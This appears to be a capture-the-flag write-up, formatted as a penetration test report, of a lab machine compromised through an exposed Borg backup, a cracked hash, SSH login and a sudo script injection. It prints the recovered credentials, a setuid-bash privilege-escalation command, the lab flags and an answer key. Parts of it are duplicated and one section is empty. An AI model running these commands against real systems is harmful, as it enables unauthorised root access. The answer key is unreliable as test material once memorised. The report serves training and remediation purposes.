# CyberKing

- **Classification:** Internal — Confidential
- **Engagement Type:** Black-box Penetration Test (CTF Simulation)
- **Target:** `MACHINE_IP`
- **Tester:** CyberKing
- **Date:** December 15, 2026

---

## Table of Contents

- [1. Executive Summary](#1-executive-summary)
- [2. Scope & Methodology](#2-scope--methodology)
- [3. Technical Findings](#3-technical-findings)
  - [3.1 Reconnaissance & Service Enumeration](#31-reconnaissance--service-enumeration)
  - [3.2 Web Application Enumeration](#32-web-application-enumeration)
  - [3.3 Sensitive Data Exposure — Backup Archive Analysis](#33-sensitive-data-exposure--backup-archive-analysis)
  - [3.4 Credential Harvesting — BorgBackup Repository Extraction](#34-credential-harvesting--borgbackup-repository-extraction)
  - [3.5 Initial Access — SSH Authentication](#35-initial-access--ssh-authentication)
  - [3.6 Privilege Escalation — Sudo Misconfiguration / Command Injection](#36-privilege-escalation--sudo-misconfiguration--command-injection)
- [4. Risk Summary](#4-risk-summary)
- [5. Remediation Recommendations](#5-remediation-recommendations)
- [6. Conclusion](#6-conclusion)
- [7. Lab Questions & Answers](#7-lab-questions--answers)

---

## 1. Executive Summary

This assessment on `MACHINE_IP` identified chained misconfigurations—starting from an exposed backup archive (`archive.tar`) and leaked hash, leading to plaintext credentials and a `NOPASSWD` `sudo` script—enabling full compromise up to `root`.

| # | Finding | Risk Level |
| :- | :--- | :---: |
| 1 | Unauthenticated access to `archive.tar` over HTTP | High |
| 2 | Exposed password hash in configuration file | High |
| 3 | Weak password vulnerable to dictionary attack | Medium |
| 4 | Plaintext credentials stored on filesystem | High |
| 5 | Unsanitized command execution via `sudo` script | Critical |

Chained configuration flaws turned multiple moderate/high issues into full system compromise.

[Back to Table of Contents](#table-of-contents)

---

## 2. Scope & Methodology

Executed across five PTES phases: reconnaissance/enumeration, vulnerability analysis, initial access, privilege escalation, and remediation reporting.

[Back to Table of Contents](#table-of-contents)

---

## 3. Technical Findings

### 3.1 Reconnaissance & Service Enumeration

Port and service discovery identified two open TCP ports: `22` (`ssh`) and `80` (`http`).

```bash
**nmap -Pn -p- -sC -sV -vvv -oA nmap_full IP**

root@ip-10-81-85-199:~# nmap -Pn -p- -sC -sV -vvv -oA nmap_full 10.81.139.185
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-15 16:44 UTC
NSE: Loaded 156 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.01s elapsed
Initiating Parallel DNS resolution of 1 host. at 16:44
Completed Parallel DNS resolution of 1 host. at 16:44, 0.00s elapsed
DNS resolution of 1 IPs took 0.00s. Mode: Async [#: 1, OK: 1, NX: 0, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 16:44
Scanning ip-10-81-139-185.eu-west-1.compute.internal (10.81.139.185) [65535 ports]
Discovered open port 80/tcp on 10.81.139.185
Discovered open port 22/tcp on 10.81.139.185
Completed SYN Stealth Scan at 16:44, 2.13s elapsed (65535 total ports)
Initiating Service scan at 16:44
Scanning 2 services on ip-10-81-139-185.eu-west-1.compute.internal (10.81.139.185)
Warning: Hit PCRE_ERROR_MATCHLIMIT when probing for service http with the regex '^HTTP/1\.1 \d\d\d (?:[^\r\n]*\r\n(?!\r\n))*?.*\r\nServer: Virata-EmWeb/R([\d_]+)\r\nContent-Type: text/html; ?charset=UTF-8\r\nExpires: .*<title>HP (Color |)LaserJet ([\w._ -]+)&nbsp;&nbsp;&nbsp;'
Completed Service scan at 16:44, 6.08s elapsed (2 services on 1 host)
NSE: Script scanning 10.81.139.185.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.28s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.03s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.01s elapsed
Nmap scan report for ip-10-81-139-185.eu-west-1.compute.internal (10.81.139.185)
Host is up, received user-set (0.00053s latency).
Scanned at 2026-12-15 16:44:47 UTC for 8s
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 db:b2:70:f3:07:ac:32:00:3f:81:b8:d0:3a:89:f3:65 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCtLmojJ45opVBHg89gyhjnTTwgEf8lVKKbUfVwmfqYP9gU3fWZD05rB/4p/qSoPbsGWvDUlSTUYMDcxNqaADH/nk58URDIiFMEM6dTiMa0grcKC5u4NRxOCtZGHTrZfiYLQKQkBsbmjbb5qpcuhYo/tzhVXsrr592Uph4iiUx8zhgfYhqgtehMG+UhzQRjnOBQ6GZmI4NyLQtHq7jSeu7ykqS9KEdkgwbBlGnDrC7ke1I9352lBb7jlsL/amXt2uiRrBgsmz2AuF+ylGha97t6JkueMYHih4Pgn4X0WnwrcUOrY7q9bxB1jQx6laHrExPbz+7/Na9huvDkLFkr5Soh
|   256 68:e6:85:2f:69:65:5b:e7:c6:31:2c:8e:41:67:d7:ba (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBB5OB3VYSlOPJbOwXHV/je/alwaaJ8qljr3iLnKKGkwC4+PtH7IhMCAC3vim719GDimVEEGdQPbxUF6eH2QZb20=
|   256 56:2c:79:92:ca:23:c3:91:49:35:fa:dd:69:7c:ca:ab (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKlr5id6IfMeWb2ZC+LelPmOMm9S8ugHG2TtZ5HpFuZQ
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.18 ((Ubuntu))
| http-methods: 
|_  Supported Methods: POST OPTIONS GET HEAD
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:44
Completed NSE at 16:44, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.18 seconds
           Raw packets sent: 65535 (2.884MB) | Rcvd: 65535 (2.621MB)
```

| Port | Protocol | Service | Notes |
| :--- | :--- | :--- | :--- |
| `22` | TCP | `ssh` | Remote access service |
| `80` | TCP | `http` | Web application service |

> **Assessment:** HTTP (`80/tcp`) served as the primary initial entry surface.

[Back to Table of Contents](#table-of-contents)

---

### 3.2 Web Application Enumeration

Directory review identified `/admin/` (with `/admin/admin.html` referencing candidate users and `archive.tar` / `music_archive`) and `/etc/` exposure.

```bash
**gobuster dir -u http://10.81.139.185 -w /usr/share/wordlists/dirb/common.txt**
root@ip-10-81-85-199:~# gobuster dir -u http://10.81.139.185 -w /usr/share/wordlists/dirb/common.txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.81.139.185
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.htaccess            (Status: 403) [Size: 278]
/.htpasswd            (Status: 403) [Size: 278]
/.hta                 (Status: 403) [Size: 278]
/admin                (Status: 301) [Size: 314] [--> http://10.81.139.185/admin/]
/etc                  (Status: 301) [Size: 312] [--> http://10.81.139.185/etc/]
/index.html           (Status: 200) [Size: 11321]
/server-status        (Status: 403) [Size: 278]
Progress: 4614 / 4615 (99.98%)
===============================================================
Finished
===============================================================

```
**http://10.81.139.185/admin/
**
<img width="1050" height="835" alt="image" src="https://github.com/user-attachments/assets/df1de9b6-2b07-4f06-b5c3-fca3d4b6e3e3" />

view-source:http://10.81.139.185/admin/#
<img width="1054" height="823" alt="image" src="https://github.com/user-attachments/assets/a6d2c8ab-98fd-472a-9cb4-cd292f6718e4" />

squid 'te tikladiktan sonra passwd dosyasi otomatik gorunecektir.
<img width="876" height="319" alt="image" src="https://github.com/user-attachments/assets/8af24912-2bd1-424b-8284-6a7e5c255164" />

<img width="729" height="398" alt="image" src="https://github.com/user-attachments/assets/0fce22cb-7565-4bfe-9ecf-40f8fdf78124" />

<img width="764" height="204" alt="image" src="https://github.com/user-attachments/assets/7dcc8abf-0617-46dd-8124-54ef9acbb769" />

Password Extraction

Identified hash in squid.conf: music_archive:$apr1$BpZ.Q.1m$F0qqPwHSOG50URuOVQTTn..
Cracked hash with hashcat:
hashcat --force -m 1600 -a 0 hash /home/kali/rockyou.txt
$apr1$BpZ.Q.1m$F0qqPwHSOG50URuOVQTTn.:squidward
Extracted Borg archive:
borg extract /path/to/archive::music_archive with password squidward.
Found note.txt in home/alex/Documents with credentials: alex:S3cretP@s3
> **Assessment:** Exposed paths and archive clues guided subsequent backup and credential review.

[Back to Table of Contents](#table-of-contents)

---

### 3.3 Hydra



[Back to Table of Contents](#table-of-contents)

---

### 3.4 Initial Access — SSH Authentication

Authenticated via SSH as `alex` and retrieved `user.txt` (`flag{1_hop3_y0u_ke3p_th3_arch1v3s_saf3}`).

```bash
ssh alex@MACHINE_IP
```

- **Status:** Successful (*Initial Access*).

[Back to Table of Contents](#table-of-contents)

---

### 3.6 Privilege Escalation — Sudo Misconfiguration / Command Injection

`sudo -l` showed `NOPASSWD` execution of `/etc/mp3backups/backup.sh` as `root`, where `-c` input lacked sanitization, allowing privilege escalation and retrieval of `root.txt` (`flag{Than5s_f0r_play1ng_H0p£_y0u_enJ053d}`).

> **Assessment:** Unsanitized privileged script execution enabled full `root` access.

[Back to Table of Contents](#table-of-contents)

---

## 4. Risk Summary

| Finding | Impact | Exploitability | Overall Risk |
| :--- | :--- | :--- | :---: |
| Unauthenticated `archive.tar` access | High | Easy | High |
| Exposed password hash | High | Easy | High |
| Weak password | Medium | Easy | Medium |
| Plaintext credentials | High | Medium | High |
| Unsanitized `sudo` script execution | Critical | Easy | Critical |

[Back to Table of Contents](#table-of-contents)

---

## 5. Remediation Recommendations

| # | Recommendation | Description |
| :- | :--- | :--- |
| 1 | **Web Hardening** | Restrict `/admin/` and block web access to `/etc` and backup archives. |
| 2 | **Secrets Management** | Remove hashes and plaintext credentials from configs/files; use a secrets manager. |
| 3 | **Password & Auth Controls** | Enforce strong passwords and enable MFA where supported. |
| 4 | **Sudo & File Hardening** | Avoid `NOPASSWD` arbitrary command inputs, enforce strict argument validation, and restrict file permissions. |
| 5 | **Patching & Logging** | Keep services patched and monitor `sudo`, auth, and sensitive path access. |

[Back to Table of Contents](#table-of-contents)

---

## 6. Conclusion

Chained misconfigurations across web exposure, credential handling, and privileged scripts led to full compromise, highlighting the value of defense in depth and least privilege.

[Back to Table of Contents](#table-of-contents)

---

## 7. Lab Questions & Answers

| Question | Answer |
| :--- | :--- |
| Scan the machine, how many ports are open? | `2` |
| What service is running on port 22? | `ssh` |
| What service is running on port 80? | `http` |
| What is the user.txt flag? | `flag{1_hop3_y0u_ke3p_th3_arch1v3s_saf3}` |
| What is the root.txt flag? | `flag{Than5s_f0r_play1ng_H0p£_y0u_enJ053d}` |

[Back to Table of Contents](#table-of-contents)

---

<sub>Prepared by CyberKing — for authorized security assessment and educational purposes only.</sub>[cite: 6]

- **Classification:** Internal — Confidential
- **Engagement Type:** Black-box Penetration Test (CTF Simulation)
- **Target:** `MACHINE_IP`
- **Tester:** CyberKing
- **Date:** December 15, 2026

---

## Table of Contents

- [1. Executive Summary](#1-executive-summary)
- [2. Scope & Methodology](#2-scope--methodology)
- [3. Technical Findings](#3-technical-findings)
  - [3.1 Reconnaissance & Service Enumeration](#31-reconnaissance--service-enumeration)
  - [3.2 Web Application Enumeration](#32-web-application-enumeration)
  - [3.3 Sensitive Data Exposure — Backup Archive Analysis](#33-sensitive-data-exposure--backup-archive-analysis)
  - [3.4 Credential Harvesting — BorgBackup Repository Extraction](#34-credential-harvesting--borgbackup-repository-extraction)
  - [3.5 Initial Access — SSH Authentication](#35-initial-access--ssh-authentication)
  - [3.6 Privilege Escalation — Sudo Misconfiguration / Command Injection](#36-privilege-escalation--sudo-misconfiguration--command-injection)
- [4. Risk Summary](#4-risk-summary)
- [5. Remediation Recommendations](#5-remediation-recommendations)
- [6. Conclusion](#6-conclusion)

---

## 1. Executive Summary

This assessment on `MACHINE_IP` identified a chained set of misconfigurations—starting with an exposed backup archive (`archive.tar`) and a leaked hash, leading to plaintext credentials and a `NOPASSWD` `sudo` script—that enabled full compromise up to `root`.

| # | Finding | Risk Level |
| :- | :--- | :---: |
| 1 | Unauthenticated access to a sensitive backup archive (`archive.tar`) over the web server | High |
| 2 | Plaintext exposure of a password hash inside a configuration file | High |
| 3 | Weak password policy (hash vulnerable to dictionary attack) | Medium |
| 4 | Plaintext credentials stored on the filesystem | High |
| 5 | Script allowing unsanitized command execution via `sudo` configuration | Critical |

These findings illustrate how lower- and medium-severity misconfigurations can combine into a full system compromise when chained together.

[Back to Table of Contents](#table-of-contents)

---

## 2. Scope & Methodology

The assessment was carried out across five phases aligned with the PTES methodology:

1. **Reconnaissance & Enumeration:** Open port and service discovery, along with web directory enumeration.
2. **Vulnerability Identification:** Analysis of accessible files and system configurations.
3. **Exploitation:** Credential retrieval and *Initial Access*.
4. **Post-Exploitation:** *Privilege Escalation* and impact validation.
5. **Reporting & Remediation:** Documentation of findings and actionable remediation guidance.

[Back to Table of Contents](#table-of-contents)

---

## 3. Technical Findings

### 3.1 Reconnaissance & Service Enumeration

A full port and service scan was performed against the target host:

```bash
nmap -p- -sV -T4 -oN fullscan MACHINE_IP
```

Alternatively, a scan with default scripts and verbose output can be run as follows:

```bash
nmap -Pn -p- -sC -sV MACHINE_IP -vvv -oA nmap_full
```

| Port | Protocol | Service | Notes |
| :--- | :--- | :--- | :--- |
| `22` | TCP | SSH (OpenSSH) | Remote authentication service |
| `80` | TCP | HTTP (Apache) | Web application service |

> **Assessment:** Given the minimal exposed service footprint, the HTTP service (`80/tcp`) was evaluated as the primary initial entry vector.

[Back to Table of Contents](#table-of-contents)

---

### 3.2 Web Application Enumeration

Directory enumeration was conducted to identify hidden paths and resources on the web server:

```bash
gobuster dir -u http://MACHINE_IP -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

Additional scan examples:

```bash
gobuster dir -u http://MACHINE_IP -w /usr/share/wordlists/dirb/common.txt
dirb http://MACHINE_IP
```

Identified paths and source inspection findings:

- `/admin/` — Administrative area accessible without authentication; inspecting `/admin/admin.html` revealed candidate usernames (`Josh`, `Adam`, `Alex`), an accessible `archive.tar` file, and a reference to `music_archive`.
- `/etc/` — System configuration directory exposed/browsable over HTTP.

> **Assessment:** Exposure of administrative paths along with user and archive hints provided direct leads for subsequent credential and backup analysis.

[Back to Table of Contents](#table-of-contents)

---

### 3.3 Sensitive Data Exposure — Backup Archive Analysis

The accessible `archive.tar` file was retrieved and extracted for inspection:

```bash
tar -xvf archive.tar
```

The extracted structure (`config`, `README`, `nonce`, `hints.*`, `integrity.*`, `index.*`, `data/`) matches a BorgBackup repository layout. In addition, an `$apr1$` (MD5-crypt) password hash for `music_archive` was found inside `/etc/squid/squid.conf`.

Standard offline dictionary cracking tools can be used for hash analysis:

```bash
john passwd --wordlist=/usr/share/wordlists/rockyou.txt
hashcat --force -m 1600 -a 0 hash rockyou.txt
```

> **Assessment:** Leaving a password hash in a service configuration file alongside a weak password present in common wordlists turned repository access into a significant security weakness.

[Back to Table of Contents](#table-of-contents)

---

### 3.4 Credential Harvesting — BorgBackup Repository Extraction

Using the recovered repository passphrase, the BorgBackup archive was extracted:

```bash
sudo apt install borgbackup
borg extract /path/to/final_archive::music_archive
```

Inspecting `/home/alex/Documents/note.txt` within the extracted files revealed plaintext credentials for the `alex` account.

> **Assessment:** Storing plaintext credentials—even inside an encrypted backup archive—means breaching a single layer can compromise additional accounts.

[Back to Table of Contents](#table-of-contents)

---

### 3.5 Initial Access — SSH Authentication

Authenticated remote access was established via SSH using the recovered user credentials:

```bash
ssh alex@MACHINE_IP
```

User-level access was confirmed and the user flag (`flag{1_hop3_y0u_ke3p_th3_arch1v3s_saf3}`) was retrieved.

- **Status:** Successful (*Initial Access* — evaluated under *Valid Accounts*).

[Back to Table of Contents](#table-of-contents)

---

### 3.6 Privilege Escalation — Sudo Misconfiguration / Command Injection

`sudo` privileges were reviewed to identify potential privilege escalation paths:

```bash
sudo -l
```

The output showed that `alex` can run `/etc/mp3backups/backup.sh` as `root` on `cyborg` without a password (`NOPASSWD`). Code review indicated that input passed via `-c` could be evaluated as a command without proper sanitization.

Exploitation proof of concept:

```bash
sudo /etc/mp3backups/backup.sh -c "chmod +s /bin/bash"
bash -p
cat /root/root.txt
```

`root` privileges were confirmed and `flag{Than5s_f0r_play1ng_H0p£_y0u_enJ053d}` was retrieved.

- **Status:** Successful (*Privilege Escalation* — evaluated under *Abuse Elevation Control Mechanism*).

[Back to Table of Contents](#table-of-contents)

---

## 4. Risk Summary

| Finding | Impact | Exploitability | Overall Risk |
| :--- | :--- | :--- | :---: |
| Unauthenticated accessible backup archive | High | Easy | High |
| Password hash exposed in configuration file | High | Easy | High |
| Weak password (present in wordlist) | Medium | Easy | Medium |
| Plaintext credential storage | High | Medium | High |
| Command injection in `sudo` script | Critical | Easy | Critical |

[Back to Table of Contents](#table-of-contents)

---

## 5. Remediation Recommendations

| # | Recommendation | Description |
| :- | :--- | :--- |
| 1 | **Web Server Hardening** | Enforce authentication and access restrictions on sensitive areas such as `/admin/`, and block HTTP access to system directories like `/etc`. |
| 2 | **Credential Management** | Do not store password hashes or plaintext credentials in configuration or backup files; use a centralized secrets management solution. |
| 3 | **Password Policy** | Enforce strong password length and complexity standards, and enable multi-factor authentication (MFA) wherever supported. |
| 4 | **Sudo Configuration** | Avoid allowing arbitrary command input in scripts run with `NOPASSWD`; strictly validate or allowlist arguments. |
| 5 | **File Permissions** | Apply least-privilege permissions (`chmod 750` / `root:root`) to privileged scripts and directories, and audit `sudoers` rules regularly. |
| 6 | **Patch Management** | Keep the operating system, Apache, and OpenSSH up to date with timely security patches. |
| 7 | **Monitoring & Logging** | Centralize logging and alerting for `sudo` execution, authentication events, and access to sensitive directories. |

[Back to Table of Contents](#table-of-contents)

---

## 6. Conclusion

This simulation demonstrates how seemingly isolated configuration and credential weaknesses can chain together into a full system compromise. Applying *defense in depth* and *least privilege* consistently across layers significantly reduces exposure to similar attack paths.

[Back to Table of Contents](#table-of-contents)

---

<sub>Prepared by CyberKing — for authorized security assessment and educational purposes only.</sub>
